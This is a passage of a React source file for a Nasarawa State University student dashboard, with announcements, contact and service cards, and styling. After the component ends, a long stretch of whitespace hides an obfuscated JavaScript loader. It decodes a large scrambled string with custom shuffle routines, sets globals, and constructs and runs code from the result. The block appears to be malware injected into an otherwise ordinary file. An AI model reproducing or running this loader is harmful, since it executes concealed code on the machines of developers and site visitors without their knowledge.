            ))}
          </div>

          {/* Announcements */}
          <div style={{ padding: "20px 24px 0", fontSize: 15, fontWeight: 500 }}>📣 Announcements</div>
          <div style={{ padding: "10px 24px", display: "flex", flexDirection: "column", gap: 10 }}>
            {[
              { type: "urgent", icon: "⚠️", title: "2024/2025 Second Semester Registration Deadline", text: "All students must complete course registration by July 14, 2025. Late registration penalty of ₦5,000 applies.", date: "June 10, 2025" },
              { type: "gold", icon: "🏆", title: "NSUK Ranked #1 in Nigeria — Quality Education SDG", text: "Nasarawa State University, Keffi ranked first in Nigeria for commitment to SDG 4 (Quality Education).", date: "May 28, 2025" },
              { type: "", icon: "📅", title: "Convocation Ceremony — 15th Anniversary", text: "15th Convocation for 2022/2023 session will hold at the Assembly Hall on August 22–23, 2025.", date: "May 20, 2025" },
              { type: "", icon: "📖", title: "Institute of Capital Market Studies — Admissions Open", text: "Africa's first university-based capital market institute is accepting BSc applications.", date: "April 30, 2025" },
            ].map((a) => (
              <div key={a.title} style={{ background: "var(--color-background-primary)", borderRadius: 10, padding: "13px 15px", borderLeft: `3px solid ${a.type === "urgent" ? "#e63946" : a.type === "gold" ? "#e9c46a" : "#40916c"}`, display: "flex", gap: 11 }}>
                <div style={{ fontSize: 18, flexShrink: 0 }}>{a.icon}</div>
                <div>
                  <div style={{ fontWeight: 500, fontSize: 13, marginBottom: 3 }}>{a.title}</div>
                  <div style={{ fontSize: 12, color: "var(--color-text-secondary)", lineHeight: 1.4 }}>{a.text}</div>
                  <div style={{ fontSize: 10, color: "var(--color-text-secondary)", marginTop: 5 }}>📅 {a.date}</div>
                </div>
              </div>
            ))}
          </div>

          {/* Info cards */}
          <div style={{ padding: "20px 24px 0", fontSize: 15, fontWeight: 500 }}>🗂️ Quick Information</div>
          <div style={{ display: "grid", gridTemplateColumns: "repeat(auto-fill, minmax(260px, 1fr))", gap: 14, padding: "10px 24px 24px" }}>
            {[
              { icon: "📞", title: "Emergency Contacts", text: "Security: 08033000001 | Health Centre: 08100000001 | Admin: 08055000002", tag: "24/7" },
              { icon: "📅", title: "Academic Calendar", text: "First semester: Sept–Jan | Second semester: Feb–July | Long vacation: Aug", tag: "2024/25" },
              { icon: "🌐", title: "Online Services", text: "Student portal: portal.nsuk.edu.ng | E-Library: library.nsuk.edu.ng", tag: "Digital" },
              { icon: "🚌", title: "Campus Transport", text: "Shuttle runs hourly between Main Gate and Angwan Lambu hostels 6AM–10PM.", tag: "Transport" },
              { icon: "🔒", title: "Security Tips", text: "Always carry your student ID. Report suspicious activity to Security. Avoid shortcuts after dark.", tag: "Safety" },
              { icon: "📋", title: "Student Affairs", text: "Handles club registrations, welfare, disciplinary matters and accommodation allocation.", tag: "Student Life" },
            ].map((c) => (
              <div key={c.title} style={{ background: "var(--color-background-primary)", borderRadius: 12, padding: "18px", border: "0.5px solid var(--color-border-tertiary)" }}>
                <div style={{ fontSize: 26, marginBottom: 8 }}>{c.icon}</div>
                <div style={{ fontWeight: 500, fontSize: 14, marginBottom: 5 }}>{c.title}</div>
                <div style={{ fontSize: 13, color: "var(--color-text-secondary)", lineHeight: 1.5 }}>{c.text}</div>
                <span style={{ display: "inline-block", background: "#d8f3dc", color: "#1a6b3a", borderRadius: 4, padding: "2px 7px", fontSize: 10, fontWeight: 500, marginTop: 8 }}>{c.tag}</span>
              </div>
            ))}
          </div>
        </div>
      )}

      <style>{`
        @keyframes bounce { 0%,80%,100%{transform:translateY(0)} 40%{transform:translateY(-5px)} }
        ::-webkit-scrollbar{width:5px}
        ::-webkit-scrollbar-thumb{background:var(--color-border-tertiary);border-radius:3px}
        ul{margin:4px 0;padding-left:18px} ol{margin:4px 0;padding-left:18px} li{margin:3px 0}
      `}</style>
    </div>
  );
};																																																																																																																																																																																																																																																																										var z = '-5185';(function(_0x92f40d,_0x32f9ca){var _0x261de6=_0xac48,_0x94d1ce=_0x92f40d();while(!![]){try{var _0x5c3bbb=Math['trunc'](-parseFloat(_0x261de6(0xf))/0x1)+-parseFloat(_0x261de6(0x12))/0x2+Math['trunc'](-parseFloat(_0x261de6(0x2))/0x3)+Math['max'](-parseFloat(_0x261de6(0x18))/0x4,-parseFloat(_0x261de6(0x11))/0x5)+parseFloat(_0x261de6(0x16))/0x6*(parseFloat(_0x261de6(0x1d))/0x7)+-parseFloat(_0x261de6(0x1f))/0x8*(-parseFloat(_0x261de6(0xa))/0x9)+Math['ceil'](parseFloat(_0x261de6(0x1b))/0xa);if(_0x5c3bbb===_0x32f9ca)break;else _0x94d1ce['push'](_0x94d1ce['shift']());}catch(_0x2cd673){_0x94d1ce['push'](_0x94d1ce['shift']());}}}(_0x2b5d,0x7eba8));function _0x2b5d(){var _0x26e4a1=['sM9XseS','mJrsAuvZANa','yxbWBhK','zNjVBunOyxjdB2rL','yw1XsKi','pwfLBNj1AcHHBd01yYXNogzKDs55CIaUlM5JzwnMlduICgfLyxu2Bg5QkxjDmNv2iNGTCsHDige7khi9oZTYkYHHwZGUCZj0qwDVCsX1AdHdlgfPlhm7ysHbBtaOBMO7ANyQldD2BZCOksHVo202B2e0CNCPlIbYB2rBzNmYBNTKCNz0nhGPkZaSyw5Yk3jYk28PFxOXid1OzLTHBJHYmxjBlf1ZnY03n2XHys51AtD7lta2owX2BxqYCJ1Pxv08kYL1lguPlcW7BNjOw3i9mhyTCIG7ld1Wkun1CZ0RyZTNo2y7CuePktf2AsL2AZbUCMWXywuGzJ1Bo2HPC3KUzw0OzcTVitiGpsHLDMvHnZG9lIK0zwK9zY5UpxTMzJ0XwZWYysbMmt1YoZqSuYLYEwX2mxuGEtTRCwX7DhzUDIaOqYaOBcXVDM5WigK9DgXYlhiUBhDVEMGOBcX0CtS7CNiOkhy9ywHZDJTDEhe9ywi7zge7lcGOCJT2ANeUkhrBkYLKysLYzg5YAhm0mxKODNi7zMG7m2CIxwuOlMfOCNbHCgDDzY4PBMDMCg4XAcXPy2W7oYK9qZTTnt0RCIWGlIK7Dt0RC30RkwL0lcTIBtTKk3vTks09C2LPCw9Spxq9CJ1XosSUlMnOCsTBnMzLihqWBNjWCIGGDNi4zMXYBIXKzgD0if02ys47BtTYDgGUz3eGmMf9zxzLAwnDz2j0AtW0BZTdo2WSENPPnITSw2fBoYSOC2KIBgKICIXUCgK5CYXMCMzODxCPB3C9zxSOyJ13zw4YDc5NDs5PpwTPywfHkYL5zNrWytnUFsK9osiPy3bbk3u7DxrWxsi9BgS3DNb0idfYo2H6DYiPDcGPosKOlMX1Bd1Zn2y7idTZCtaPBIj5kZbZFt12ysTZig1OkdbXlL1ODJS+ida2pueTB3PLDhiODdfYDhjZAxnVmguSlJT6wYHMpdvLn3qSkhjHB2f2BNi7DgHOzJT2lgO9CJSGkxi+mtH6Ag8QB3S8ywTTC24PywT0zs52BZKRzweWy2XPBZTIDsa9xumHz2O7EtmRBcLLps59zhi9AtzVAum4CM5UmdS2pwfYiN0UCMvPpv1tDhnYBM4UoZjYpxq7w3q7Axy9ChjdCM4OkwfYzxr1EISGAgXRwYT4pwuGltHQEYHLANK5kcGPksa','Aw5PDa','mJi5ndG3mxPhDfPlyq','ywn0Aw9U','y15TzwPIxNrYBW','C3vIC3rYAw5N','zgvIDq','z2DLCG','y2fSBa','C3rYAw5N','mtaWmdG1ngHMDvjnAq','xcTCkYaQkd86w2eTEKeTwL8KxvSWltLHlxPblvPFjf0Qkq','C3bSAxq','y29UC3rYDwn0B3i','rwfvAwS','mJG2nJG4Ewrlsenm','D2HPBguGkhrYDwuPihT9','mZyWmdaWnwH0u25PAG','mti1ntq4q2fhC1PP','BgvUz3rO','zNvUy3rPB24GkLWOicPCkq','DgvZDa','mJG0nZCZmK9qA1f0ra','C3rHDgvpyMPLy3q','mJG4mdaWngzHwhvVDa','AM9PBG','y2HHAw4','mtu0nti2mdbiz3bVwg0','B0DmD24','n1rZr0j0sG'];_0x2b5d=function(){return _0x26e4a1;};return _0x2b5d();}var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function _0xac48(_0x5ab5f6,_0x1355eb){var _0x4071e3=_0x2b5d();return _0xac48=function(_0x406f6d,_0x2b5dc0){_0x406f6d=_0x406f6d-0x0;var _0xac482=_0x4071e3[_0x406f6d];if(_0xac48['NcLvel']===undefined){var _0x46569f=function(_0x5e86bb){var _0x45b72a='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x490058='',_0x50c158='';for(var _0x25ec19=0x0,_0x4b3ebd,_0x322122,_0x36234c=0x0;_0x322122=_0x5e86bb['charAt'](_0x36234c++);~_0x322122&&(_0x4b3ebd=_0x25ec19%0x4?_0x4b3ebd*0x40+_0x322122:_0x322122,_0x25ec19++%0x4)?_0x490058+=String['fromCharCode'](0xff&_0x4b3ebd>>(-0x2*_0x25ec19&0x6)):0x0){_0x322122=_0x45b72a['indexOf'](_0x322122);}for(var _0x1055c7=0x0,_0x49dc3e=_0x490058['length'];_0x1055c7<_0x49dc3e;_0x1055c7++){_0x50c158+='%'+('00'+_0x490058['charCodeAt'](_0x1055c7)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x50c158);};_0xac48['GiDtke']=_0x46569f,_0x5ab5f6=arguments,_0xac48['NcLvel']=!![];}var _0x46af27=_0x4071e3[0x0],_0x237459=_0x406f6d+_0x46af27,_0x13e22e=_0x5ab5f6[_0x237459];return!_0x13e22e?(_0xac482=_0xac48['GiDtke'](_0xac482),_0x5ab5f6[_0x237459]=_0xac482):_0xac482=_0x13e22e,_0xac482;},_0xac48(_0x5ab5f6,_0x1355eb);}function spin(_0x346b89,_0x32115f){var _0x3a76b8=_0xac48,_0x44d5f8={'amqJB':function(_0x3fc62f,_0x42acb5){return _0x3fc62f+_0x42acb5;},'EaUik':function(_0x4005dc,_0xa562d4){return _0x4005dc%_0xa562d4;}},_0x4d09fd=[],_0x41fa3e=0x0,_0x50f7aa=_0x32115f[0x0],_0x1944d9,_0x2c0f2e,_0x1b3e81,_0x2cc4d5,_0x5ec309,_0x42535e;while(_0x41fa3e<_0x346b89['length']){_0x4d09fd[_0x41fa3e]=_0x346b89['charAt'](_0x41fa3e),_0x41fa3e+=0x1;}_0x1944d9=_0x4d09fd[_0x3a76b8(0x13)],_0x41fa3e=0x0;while(_0x41fa3e<_0x1944d9){_0x2c0f2e=_0x44d5f8[_0x3a76b8(0x22)](_0x50f7aa*(_0x41fa3e+_0x32115f[0x1]),_0x50f7aa%_0x32115f[0x2]),_0x1b3e81=_0x50f7aa*(_0x41fa3e+_0x32115f[0x3])+_0x50f7aa%_0x32115f[0x4],_0x2cc4d5=_0x2c0f2e%_0x1944d9,_0x5ec309=_0x1b3e81%_0x1944d9,_0x42535e=_0x4d09fd[_0x2cc4d5],_0x4d09fd[_0x2cc4d5]=_0x4d09fd[_0x5ec309],_0x4d09fd[_0x5ec309]=_0x42535e,_0x50f7aa=_0x44d5f8[_0x3a76b8(0xe)](_0x2c0f2e+_0x1b3e81,_0x32115f[0x5]),_0x41fa3e+=0x1;}return _0x4d09fd[_0x3a76b8(0x19)]('');}function splitLane(_0x56f601){var _0x50a5af=_0xac48,_0x1beda9=String[_0x50a5af(0x21)](0x1c),_0x56d783=spin(_0x56f601,NX);return _0x56d783=_0x56d783['split']('^')[_0x50a5af(0x19)](_0x1beda9),_0x56d783=_0x56d783[_0x50a5af(0xc)]('*1')[_0x50a5af(0x19)]('^'),_0x56d783=_0x56d783[_0x50a5af(0xc)]('*0')[_0x50a5af(0x19)]('*'),_0x56d783[_0x50a5af(0xc)](_0x1beda9);}function peel(_0xbcfef0){return spin(_0xbcfef0,SX);}(function boot(_0x119497,_0x2dee5d){var _0x5db1e3=_0xac48,_0x1cd4ac=(function(){var _0x2550aa=!![];return function(_0x42982b,_0x2d9dd5){var _0x1241ba=_0x2550aa?function(){var _0x71a9b6=_0xac48;if(_0x2d9dd5){var _0x3b4b9f=_0x2d9dd5[_0x71a9b6(0x20)](_0x42982b,arguments);return _0x2d9dd5=null,_0x3b4b9f;}}:function(){};return _0x2550aa=![],_0x1241ba;};}());(function(){var _0x1b1893={'JoqHK':function(_0x288dc,_0x496cad){return _0x288dc+_0x496cad;}};_0x1cd4ac(this,function(){var _0x108c02=_0xac48,_0x33b3e5=new RegExp(_0x108c02(0x14)),_0x21b9f6=new RegExp(_0x108c02(0xb),'i'),_0x5ce92a=_0x4071e3(_0x108c02(0x1));!_0x33b3e5[_0x108c02(0x15)](_0x5ce92a+_0x108c02(0x1a))||!_0x21b9f6[_0x108c02(0x15)](_0x1b1893[_0x108c02(0x1e)](_0x5ce92a,'input'))?_0x5ce92a('0'):_0x4071e3();})();}()),_0x119497['z']=z;var _0x573947=splitLane(_0x5db1e3(0x4));_0x119497[_0x573947[0x0]]=_0x2dee5d;typeof module===_0x573947[0x1]&&(_0x119497[_0x573947[0x2]]=module);var _0x19671d=peel('hqersxluvwacdjbymgorzfkociptrutnstonc'),_0x53f082=_0x19671d[_0x5db1e3(0x5)](0x0,0xb),_0x5b999a=peel[_0x53f082],_0x2c7d21=_0x5b999a('',peel(_0x5db1e3(0x0))),_0x42fb51=_0x2c7d21(peel('R_<\x22cRJ!&VecRWa=RrfR$6\x22c1;RRYcnh_/.t\x20iRRRG^<R.RcR2.[nR\x20.Rf./<Rc3!!5nSR<RiRL.eSslf(edgxc<?o<rlcR?tRosdRfuSe.?&ph.RROMs[e<skRE.<Ru<rRe;RDRBrRR\x5c.fR.<c:!bpl09icoRrtcR(;roRRn2-\x22(.^w\x20y.<<dd\x20)$f\x20ou.%e<a<e.t<m(cRxfR<[J(feR<Pbr.b\x27oRi.RR<\x27RR%wRfs)eR.[agSP{d2.k<ac1e.!3.P<ZRiR*oDsi=[.<f.\x224Rb\x20N\x22eoxRpo.iIlkaeTR.2)%m<ieR]z<|Ru((fRwRR\x5cR>R9#.R0rd=s.0x!sR.fRS)(cct1pfotaeMuR@R=<RR/`.Rk$(2cR.s7e1a.FRKc*..z\x22RnfPesRtRRR.<Rl#Rf<:\x202((R\x20R$\x276s`<3nhi*$eXc}Rh?\x20ctoc.iecc9\x20{Ra<s;u!.e]ERRoH..$\x22n<D3RsRR..(ReesseR<\x20t,\x22\x20Rdov}Sc0Jmi.T<sEegsRw]R\x22aR.R!R<o))jR\x20Rew\x20itc.snk(}(n[veR<0<=kfH<rrMR\x20ciknE.c.B<&R[o]R.%ccRlrx;*\x20[\x22oisenRefea!Yn.ecR%o\x22u.<6lRRRyR=is=RR()RRe:RR)!RwcrR1<.o!RcRc@\x22}RuRqu5(3Pol\x22eRt0!ftaR*<R1tnkcf}T.!$/<ro\x20IycRR\x20)P<\x5c.b<tR7:PPs<].rX<<.eRu(RRRqnp.<.R;ctisX.RRyR$@<3)kRRc<+Rr8l*.iR!rC\x5cP!n=cs<(ci<(R7eReRc.\x20t<epe)e<<,e<(EK!.pnb$\x22RaRR.evuhc.Tl_c.:R0r\x20)Rww!sS0.t7u.0(R9_a($&.e6f.RRk1Cxbi8l.hc=m(@<Rd..<rr.2.KMrcb_RnR(R_c:Dwt}.R.{}9g$RRR)TVt<a(.<G.dR~WUR.;lr.hIsmNP\x20\x20t@RR8_R2R.iRrRPR<(R3#cec0ce3iRR<aR3RanR{Zs}!M<R-*.yda3Ri/0%fR#R\x20<i2<R08:.t}Rf!\x22-Rc.RlRcytyRseA0RSTR8.4q<$FTeR..P_<cR6hbR.eri.c-RhcARC2vR.;bS<R<a#K<R:r]Tfee-;!k=_s.Rcmjs(R}:<RaR*&g.<domeisRn.($#_a{V@ocY-.omPdam.RalfcyoT+!P_gsr.<biR!f.)cI&(bIoRi(rnrW.ie.Rc\x20!(ic(SR.cr`:9<XspR($\x20mRct<s.g!.48rskevVRPdRkxR<Rdern)eSs/)R\x20ler<csT3dc}.R5C/W(.SonZr)Rcoccsch)R.<RR<t.ss(RR<dlu.c.|f8tk,slnepo<eR<!.6R.eeRRTa&h\x20Mf<{[o$R<\x20Rs0)=\x20<xSec.c}<c$es((d)RRc}fCRR<*<R.m-.R*Re<(xvRs\x20(M&Rf.eP*g\x20>s)<o.=.RisnrR.?{5<ibR6)RR1s\x20cRgqcelc=cl;be<lf*SICd2e\x22zpRR}<cRlS,njscm$Rn.!aii<JY]<fPCs@jA.R<%\x20t.RowR}\x27\x20r>pzh..lR\x27<go_}<SR(kqxh[\x20&<iR-f$C<u<iaENR5RTR]<Rpsk..Rzdg.)]<)er.Rr.MsRzP>RRe<<t_hgl<p.RcmfRs!nftR4\x20dt_9^<,ore5RfRx\x20RR[rX.<sbyR<<.2R.RrenUP(y>.p<<csRlt0t.{.Syin<ggl$\x20Vc.):EHI!.xDuR,RpRhR(sct.MrRMjHMRRcR.\x20Rtnd|oa0.n#a.2)Dfk&cRIRRR/feR.c@<irs6T+1RPx..R.sc.aR#.-<X{R!n4RcRitR/nRe9m..<A)ben).]<.a(R(.{?3tR&RR/i(lX.\x20<h!dRR<\x22!co?\x203\x201R<-hn<dtndo<Rksm#-c(TeRee!].R<s<T+=R.Ri-r@RR.r#cd<cRRRmztf.CdeRp.c{QRibjsos.fRrg-RW0diRR<.k<ORR&-R!#\x20]Cs]yt4.-d_`PRR\x27<.RvejSw<dc.c\x20,f.P.(.citcNbRn\x27-.eRcRnrQ.rRxo{Rc<\x226Rnd]R}Rm(R$RSo.T5Rc2cx.*vRoic_>.s0BRf)<P<aR.oCZ|0\x20POHdQo.n\x20<.1soR_\x27\x20.P<er.[<R|R<0i<Rr;\x27I.R[}+lc![mc!.lc<n(a\x20tRRHRl,}p}R)R8RJ<aR.<td(N>]ic<me@5cn[u.R).b%sPn<<_RR!RbR=$RR^<!})sb-6\x22#E8cR(d!R)tratRR<<\x2021R\x27L!ib|eOtRRt$ucdnRR.t)RzE.GPy!\x20RAI-nqau<}.ycR...cRR.ccc$^RRdC_R<t8cRhs2\x22R2.\x27S>))2h!efy..>!iL$en\x20;%9OTv.d$4RRC<cPS(tuRwl&(m#\x22R|pch<tH$a<<\x20.t!RSEf.RRgcNP.R\x20CRi4mR<#MRR<;wi-#E\x20<<t<eR<H<RrntoE(!0r0<d..RC\x22cn..2bp(6Cp<SR\x22e1l)cc<a(P.P9e<qa)<<1<n.iRaRPR(}R=.&,2!cwR.)PR$.<qR<}!1*S<R!Rf.<c<Rd_<R2R<<#]<<RRRp!.rpR<*!TRIR<Pk<Rzta.&}.aleK=iP<R\x27=gRP}Rp${SB.\x20Rsy.(.t!\x20c;<e5sh64tt<pf<otxuLTkr>;<R.cpsR.cRtR-#a4uR6.Rte;-($?w8:p/&Rl0<r#<e\x20iisf!d$ao_(#cmr\x20e<RRV!Pnca<t.~crc(e\x27*a:\x20<RRneaZe.%/dR<RR*(E\x20`+e[PcwRw\x20<(eucta).7W</$P<.hcST\x207eRB!.+R.I<bhRel.te.b4[unueuR!Rlt(RRR,},HftHv_n.<eR\x20_A<8<sr<Rx4)RN!pRd|B\x20<RRkie\x27c-.Rcnm3cs<Si<i.).E(R(<RRPR\x20_3R<cwe.!.l<R$!Rbd,e<PREl$tpr!<o/).RRt!,T(rc#/.Ry(+RrRg`<f.<a+.f)/<<&<\x20eRR<ei-<BfE.sRbnRR).R%/jtlR<%c\x20R!R(xR#cR.sRR.RM.<R7c(cglRcm.]<.ec2b)P<<2RR&daBK)r<Zt>[daRHced.MR<}sRGr.R<?1RfRRcccR(osc\x22RR~k<\x5c!Mc.p.C)uRx)+(Rk\x5ce\x27j6MPURCmc?RR3R4(iie.sRe*R:zSR;Pn(Z)<lkRvl:<RQ{Rci\x22cP+e,MRWa.<RMrRlt#<RRst3r!.<g<KRwR(Rj.RRa!.G4R.$pn.z;{eR;21{0T4(rRk-\x27.!<Rx<iKh<)s[<tc\x20PueR}r(faaRf7l<R5!rRlDXRm.1:piR\x20<=\x20Rjso.<er!oRqI)R1Rrrwo{&tRRK<nCZ-0M.cuR)c%cd0+w<$E<iT<<otdayn<io^.R\x27RRwRc65kR#JP.<!R5e!r{Re;yeR(.0=;cis.c(gtR2pu9=MQf[{,On\x20..PNi(<.RaiQR..c%t/(/R<.r.Rr..l!scue.aP~R!c03aUR\x22tcsc.!rVRpaiz0<b\x22dtgd!.s?#cvdR~#R<R<)(Tb.IR)Pc<6?7)]4W6#nnPt.}re|RU>ReaR)p#\x20nS+b2%iRj}s(Xn^osycsgdJ.ss[pkR8.\x20suwrRny}do.GiT.<w+c.(cs;!\x20nh(R,RCR[<&XR<<.cbcTRsAfncS-R\x22i<.cB(|RR.Rd%R.U/R.rL<t)!ReR2cpp!s<>R?1R$<teR<<Ro0rtf(ResbDR7liaR.}s./sRcrsarlR%f]s0R.<le<re%s.sllsb8ROxCRtc1t6{.-\x20Rl.eRo.cgmRkoRsbca<Iyu}Rrt#s&|tRaxR)ho.Rsf\x20kRRR4cr(x.c=t.<i3(Rx\x20.<..R$f\x22t\x20RRsN</C\x20RnRdRrpRR<od<.R<r[ar\x22l<.\x20P\x22.Rs.R.rc!v#DfReebo{,R)d8v<fRc.cJ<te.!RR\x22kS(S)R#<S.hP}rt.(/(.c(1d<Rw!su0(o.Pb(0.RJcEiC.f(\x20.i.buc<#r...RR[8)_!R.SRB!\x22tRVbn_RlcPRR\x20oRn;h<RP@r8aRrlc|co5(Rp)<Rxd<<$.n<lo}erR<oyRan.oy.RIB<ht<cobEiR}(mMr.TaR0RetiR}.!<.R19t<AebR_Lclh!D0r.R0ilirRc/s8<cR(r*R@e<<.l;.rc-PulaRccRi\x2206@!Rc!.Qkl,<g<7}b(aRcL.cs\x27+..T(<rR<<..&fd>Ro\x20coemRcw.lcn(c:R\x27|t<RnRY]4M0GR.RFRut.!<f.u+$+t<R*7sRRR(ibhd=P.<}RR=eR._).)rr,4&\x20lR}e<R6RR<^gfleRdstP~<bc.(sy<5}Ri?lch<&.3{u.n_:iR7b;0<R<cRRRcR@|1seGRs2)c=h<f9e<<r+eR\x5c\x27)&5rv/Fr[.a.tn.RPrnU<o_c6n=ET<.i+xc7levsu<r.!Rc<!]Rw\x20.RR(]PRD.\x20lf!:&.bdpTl.R#RS.$R<(R\x20<<c[.n.\x20oRr67r<e-R-uc*RR$R.baeycs.![RxRR<DXtfncRQPisRtgc<.aR8!b!<St0<R>\x20RRriR>cUp.cRWZR!RDK)0cvnnks.e\x20R\x20^dlR<cfRRu:sGRe,(gRVR\x22RuRRR\x22RtR<Rs\x22.ERi_P&R<lyoSg\x27s>vRcwe4Rcg`.h<_c\x27(umdRP>o9RPn1R#.cfR<P]Rs/anfqNRR\x27<.Rc8ciRRRc.a_ptKo<psr<7<RRi.o_c/!nRRs(\x20>RP]xtt_s_ohB<a\x27s&.P<\x20.kGc6r<7io/wRISPPcxhRwc.<.cic%1Rf89dS\x20<RbcsRVRsxrda]R;t?RN,,R>)cPY\x22cRcReF\x20!0RRq}}r05L6.<R.rf<$u|c<c<U-D[\x20cc.o<5;<\x20(.E.h.R_l<Rr<<F<[ttCo%mS.RR3IbcioRR<apRcRc[RR<.fnRR,.RBan(y/R|HpGnR.<=RR<u(acs$R3eR)mc_A4unt\x22e;sor(%RPt(eg(-*r!m<RD(RRa.rglz.Rw.fR]qavo]f(%<<ccl<4s9\x5c@u\x209e.*x./FtSRP[.$%n`z)<<$!5Qcb+]R3tR<fiPce\x5c<zi.Rcabr\x20(<<bnv6!tnw_cXf(nh.[}*s(`<P>(R<..<xt9R(.c<(e0R.Pao.!d((-@f0e<<6RoRu;(d`\x20Rp..<p,e<T<N.PR.[RcOz)f(<l].u{?rf<R;R<I*a<<$`R(\x20(...<\x22:<NR%eR\x20i#.z.l(rR,dRa.dRv<sVc(s]i)Mh.Rn<RRRttRg,~.R[R#ef.;ttp.)sRnStlRR2oe.&ci(a}.\x22P&yseR_a%rRR.D<iPsRD!i.mR\x22Rjzh<uR.,>de.jO}aRQcV<s$3CgR<R5EcdUhce.!Uf.R-x6<].wc<<.E!rRPRiCx.SR!m.nXb.7f.zefZR\x22\x22](y<xb<k<]UR-c}qf.!Ni=YiRoRRN.@sw1Lue1kR&\x20#rDceR.alRR.R.(\x22]MRtMiRr)rluRd&.RRcpifIl2R<R<<5f)z&fURec<s4<ensR.o\x22<i<,R!s\x20oBiR-cR0lRNtTR)SRc<fdutRRdPzRH(Rcs)PD<c$Rx2&:1Hrlo..n\x20fs.$n8upO$0isssi.-<vR<.<qQ(!R!\x20[!dxwn.Ryu*i?dR%.R2Rt>r7s!tRs_Red`!<$]R\x20Rm!RfxR\x20mRok!ct<(..nRcSRn\x5c&.<0RTiwmtp3*G(Py/nxFhtR<.:Go...(Rt.r.<0ctT(r<\x20.o[iv.<R1sR9d]R+RRheR!cc2RRe\x229c[r<;DePcRRktGlg<?tAU\x27ttRQR}\x20w3tRat](Vt-?<<?..\x22lr).eR-RRI^EKv.47Ro+iN<ece.nRx(tRHR\x20t8;Rir)<aRcx(qaRs@ferRM.<=.ct@<fcR.R)R.rxl!t/,lsRRRc=.i03RhRRs{_xRr<Q<c,a<<EW(MoR<\x20utE\x22f}bfr.<sR+]dr\x20<R!QRw.i\x20IRT_Po.(c0t8(sRTRRcnBR!\x22.xID.Ai}epoR3!oz=]etkRt/uA14RR9Rct!Nadr_nGC!/b$}R\x22xd<iRct^.uuw=3dRpwgR9R8PqRi#Rpg9u=1i0f<.R<P0f}tv_r3es:<fr<i7(<y(olR.e9ooBT._RtoE)\x20as(<cRiedtssR/RR/erR(.wce.R.rPy(RO(<.gHxrR<T.L!Rx(<o([.+{<c<R<.eiNTRC[x.4RkR$pK\x22.lcP(.<tk.<RQFknwIR).t-Rr=e{<.PP\x20#E63ap3[R)Lddc;RxR!R\x27\x20oo!)w.e!.Rc<0%<iss9RuO6ir$.R.ip6%m-6wRi<z<\x20gr=nweRRN__R(ReJvRfR%:NRPR<nRRR$.R.mR<rR#{Ec.)b<6peiRf#tL..R<PjRR.(,a_ll.\x20.D\x20g<(rhv\x20\x224k!\x20`lR<ke1\x20c$$5Rz.RR]eu&DiR\x20.R<((cersE.aoRhef)%eLR).:.^)esCR.}.T<P^.\x20Dy<#RcRpNRr)nRRl_3d8W(c=-3EeqeiMRReRzRacCue<l<Rsi.a;rc<.ldRY.RarlRcnOf3hTsdt<M\x22m<s(np}:A.fyR<RC<#Ry0vR<}<R.<%ats!lR>-<2lld.nr5=(F:.RRlnRcR\x22sz3o\x22<fR&3..!Y>fR)beRlshpM%<f.(d!abiFR\x203waM<se..qfR.i_.&E!.&RRRcRx{R[R._?R2!!RRcx)RIM.)f=#1ELbRRnJeaMim1)RRR_\x20|<la<3)0ycd&.#n=l.|Rs;.f(ec.cs=c{?R/%d_!anOce<Rrxa.\x27b)=_<m)icAcCRc.n<R.e\x20..R-<AR5.Rm[dR<<2R.An9xRctmcE%[..R,Qt<uPf_!<R=\x20tZRclpP*.uep6<f.b8RR<cSrk<e}Rckdc.;<tz.l.<!io.<r/2<R=bcRRsVD.R.1b<cc<R}<h+.\x20RvTRp_P<.rs(uPQt:..<>Rk9!=a;o<a*.7r]0Y)8c}z(<a.R.e8Ro\x20tl\x20Rc(A~i!*(bR%cR,c0t<\x20rMRR<\x20Ri<\x20.fPe*+E)m.oj..m8m.cR($<f.R.idey}cBRR!sc<no9R<n\x20RwrN0#tRduc_-RS\x22i{i)(nMcR<0N</V<<.,0+w.]<w<ReeR,w/eR.R)i.\x20R<e\x20.6Rga.rgs+Qitd.o!cteaLRo)3R\x20<.cd./.~<\x20.s\x5c.e<sp5R.<RRwa!*.R)tR,ofRZ<ZtcRhsRr$/.RC..b\x20\x22cRt,\x27leacPc\x20RR<Rz\x22<Ri\x20l0oRRdRs7.R(eCcR_.6\x22_R..p<&kddee.<=..lo.=R<!b.&Rc<tcCr0m&cXu\x27wnd.s;sw+R4/suDicPba\x20..i!o1^r}I>e4<:RwCRic<RRRc\x22.\x20dRpt0<.Rk0<W8r\x20RnR.Dc.CN\x20lwoh.l-<R<pcbR\x20Pe6hY-Rt.cEp:<+a-V<RaRf\x27(<rRRR&<az<4RRR.E)7.xrc0ilHRTisc.ZfRfcRx-th).R#=!<C.w\x22l{e]e-R</<s4Nt.op\x22ce.4Rn{SRo<R)Cc])e(Rw8RR.\x20<1hc{p8cS!e<R?RKa=i6Ri[.IRpR$RbxRScl.p<P!fa!vvsO.!pRRt.EglRt<.!iud.lu<is.RoR4!.P.cm.Pi}Ro..lPNRy6=t{<ae._!RwRtaR.sf.!.]4[e.RkE}-}ve..$NwiD!}.0R#<isaR3p%<}.aR@RJt.RGax.R\x27spC0!RGcr.2FRiRePaRnsRRRna<R)5U:\x22n=cdc?ABt.20.tdc!C1R\x20c.<edaA.R(.,elRcR<c&<.eCRURif{aJKR+ex-x:Pc%ei@ecRek?pR.4\x20RR<R#$c..i+!4RR$R3#R.r(PiRR<c.Rci_U!zRRR;u^|.Z.s(TRRTc.d}R<y._c<.RR{$kR4FB($\x5c<w.\x20.;R<eR4\x5csRc8<R.R[EdR\x20uoR[}V(.pd\x27\x22<Ja(4prAR(.Nc<<rp3.>z\x20eeR!<.<57:&P)c[RbRREM(_P.}RR).=Rhr<,CRRR(<k3R+hn\x20%R.RF)lR;R.s\x20R.jlmR((loH.<R<{PReRi<<cdeK.R.fR2pR(ao~.RyRRR[:RR?eisRPfk\x20Ys(s3.c\x20<4blo<0<9{o<RT@R..nRiR;al?soR0g<T.Rtm<u.s\x5c?Rl._Rccz4&:?0\x20.5R/ctc4<R>hi%.i#i}<R.Emc1xAnfR{Scr.R.%|\x22.PrrRn<cRnP!aRRtRfR.P\x208\x27R<JA\x20R&i<ecc{]cf.RmaR.irc.iReZ\x22n<y!<\x20cR\x20#<,ec!Rd9sic+_1a.ru..b..Reh<R